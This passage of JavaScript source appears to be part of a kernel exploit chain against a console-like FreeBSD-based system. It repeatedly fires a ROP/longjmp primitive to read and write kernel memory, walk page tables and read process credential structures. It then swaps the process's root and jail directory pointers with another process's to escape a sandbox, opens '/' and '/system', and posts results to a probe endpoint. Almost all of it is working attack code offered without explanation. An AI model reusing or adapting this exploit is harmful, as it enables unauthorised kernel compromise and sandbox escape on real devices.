p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandCPt = p12fdReadQ(p12rtOut);
p12shCandCPhys = p12shDmap + (p12shCandCPd & P12_PTE_2M_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandCPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-C', `va=0x1200000000|pd=0x${p12shCandCPd.toString(16)}|pt=0x${p12shCandCPt.toString(16)}|phys=0x${p12shCandCPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
const p12cDPdPage = p12shDmap + (p12fdReadQ(0x11000 + 75 * 8) & P12_PTE_ADDR_MASK), p12cEPdPage = p12shDmap + (p12fdReadQ(0x11000 + 0 * 8) & P12_PTE_ADDR_MASK), p12cFPdPage = p12shDmap + (p12fdReadQ(0x11000 + 31 * 8) & P12_PTE_ADDR_MASK);
let p12cDPd = 0n, p12cDPt = 0n, p12cDPhys = 0n, p12cEPd = 0n, p12cEPt = 0n, p12cEPhys = 0n, p12cFPd = 0n, p12cFPt = 0n, p12cFPhys = 0n;
let p12cDPtIdx = -1, p12cDCount = 0, p12cEPtIdx = -1, p12cECount = 0, p12cFPtIdx = -1, p12cFCount = 0;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cDPdPage + 0x48n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cDPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12cDPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cDPtIdx = -1; p12cDCount = 0; p12cDPt = 0n;
for (let p12shJ = 0; p12shJ < 512; p12shJ++) { const p12shPe = p12fdReadQ(0x12000 + p12shJ * 8); if ((p12shPe & 1n) !== 0n) { p12cDCount++; if (p12cDPtIdx < 0) { p12cDPtIdx = p12shJ; p12cDPt = p12shPe; } } }
p12cDPhys = p12shDmap + (p12cDPt & P12_PTE_ADDR_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cDPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-D', `va=0x12c1200000|pd=0x${p12cDPd.toString(16)}|pti=${p12cDPtIdx}|ptn=${p12cDCount}|phys=0x${p12cDPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cEPdPage + 0x890n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cEPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12cEPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cEPtIdx = -1; p12cECount = 0; p12cEPt = 0n;
for (let p12shJ = 0; p12shJ < 512; p12shJ++) { const p12shPe = p12fdReadQ(0x12000 + p12shJ * 8); if ((p12shPe & 1n) !== 0n) { p12cECount++; if (p12cEPtIdx < 0) { p12cEPtIdx = p12shJ; p12cEPt = p12shPe; } } }
p12cEPhys = p12shDmap + (p12cEPt & P12_PTE_ADDR_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cEPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-E', `va=0x22400000|pd=0x${p12cEPd.toString(16)}|pti=${p12cEPtIdx}|ptn=${p12cECount}|phys=0x${p12cEPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cFPdPage + 0x828n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cFPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12cFPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12cFPtIdx = -1; p12cFCount = 0; p12cFPt = 0n;
for (let p12shJ = 0; p12shJ < 512; p12shJ++) { const p12shPe = p12fdReadQ(0x12000 + p12shJ * 8); if ((p12shPe & 1n) !== 0n) { p12cFCount++; if (p12cFPtIdx < 0) { p12cFPtIdx = p12shJ; p12cFPt = p12shPe; } } }
p12cFPhys = p12shDmap + (p12cFPt & P12_PTE_ADDR_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12cFPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-F', `va=0x7e0a00000|pd=0x${p12cFPd.toString(16)}|pti=${p12cFPtIdx}|ptn=${p12cFCount}|phys=0x${p12cFPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
}
}
let p12ourUcred = 0n, p12ourFd = 0n, p12ourCdir = 0n, p12ourRdir = 0n, p12ourJdir = 0n;
let p12shUcred = 0n, p12shFd = 0n, p12shCdir = 0n, p12shRdir = 0n, p12shJdir = 0n;
const p12fdRead20 = 0;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000002000000020n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdProc + 0x40n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x20); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12ourUcred = p12fdReadQ(p12rtOut); p12ourFd = p12fdReadQ(p12rtOut + 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000002000000020n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12ourFd);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x20); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12ourCdir = p12fdReadQ(p12rtOut + 8); p12ourRdir = p12fdReadQ(p12rtOut + 0x10); p12ourJdir = p12fdReadQ(p12rtOut + 0x18);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000002000000020n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shProc + 0x40n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x20); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shUcred = p12fdReadQ(p12rtOut); p12shFd = p12fdReadQ(p12rtOut + 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000002000000020n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shFd);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x20); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCdir = p12fdReadQ(p12rtOut + 8); p12shRdir = p12fdReadQ(p12rtOut + 0x10); p12shJdir = p12fdReadQ(p12rtOut + 0x18);
probePost('p12sh-fds', `our_fd=0x${p12ourFd.toString(16)}|our_cdir=0x${p12ourCdir.toString(16)}|our_rdir=0x${p12ourRdir.toString(16)}|our_jdir=0x${p12ourJdir.toString(16)}|sh_fd=0x${p12shFd.toString(16)}|sh_cdir=0x${p12shCdir.toString(16)}|sh_rdir=0x${p12shRdir.toString(16)}|sh_jdir=0x${p12shJdir.toString(16)}|k1=${k1Count}`);
let p12fdSwapWr = 0, p12fdRestoreRootWr = 0, p12fsRootFd2 = 0, p12fsSystemFd2 = 0;
stage_write64(stage_view, p12rtOut + 0x00, p12shCdir); stage_write64(stage_view, p12rtOut + 0x08, p12shRdir); stage_write64(stage_view, p12rtOut + 0x10, p12shJdir);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12ourFd + 8n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdSwapWr = stage_view.getUint32(RESULT_OFF, true);
p12fsSetPath('/');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fsRootFd2L = stage_view.getUint32(RESULT_OFF, true);
p12fsSetPath('/system');
p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12fsSystemFd2L = stage_view.getUint32(RESULT_OFF, true);
p12fsRootFd2 = p12fsRootFd2L; p12fsSystemFd2 = p12fsSystemFd2L;
probePost('p12sh-fds-test', `swapWr=0x${hex32(p12fdSwapWr)}|rootFd=0x${hex32(p12fsRootFd2)}|systemFd=0x${hex32(p12fsSystemFd2)}|k1=${k1Count}`);
if (false) {
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12fsRootFd2, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shRootRd = stage_view.getUint32(RESULT_OFF, true); const p12shRootNames = (p12shRootRd > 0 && p12shRootRd < 0x3f00) ? p12fsParseDir(0x10000, p12shRootRd) : [];
probePost('p12sh-list-root', `rd=0x${hex32(p12shRootRd)}|n=${p12shRootNames.length}|names=${p12shRootNames.slice(0, 40).join(',')}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12fsSystemFd2, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shSysRd = stage_view.getUint32(RESULT_OFF, true); const p12shSysNames = (p12shSysRd > 0 && p12shSysRd < 0x3f00) ? p12fsParseDir(0x10000, p12shSysRd) : [];
probePost('p12sh-list-system', `rd=0x${hex32(p12shSysRd)}|n=${p12shSysNames.length}|names=${p12shSysNames.slice(0, 60).join(',')}|k1=${k1Count}`);
p12fsSetPath('/system/vsh_asset'); p12_frame(5, stage.backing + 0x13F00, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12shVshFd = stage_view.getUint32(RESULT_OFF, true);
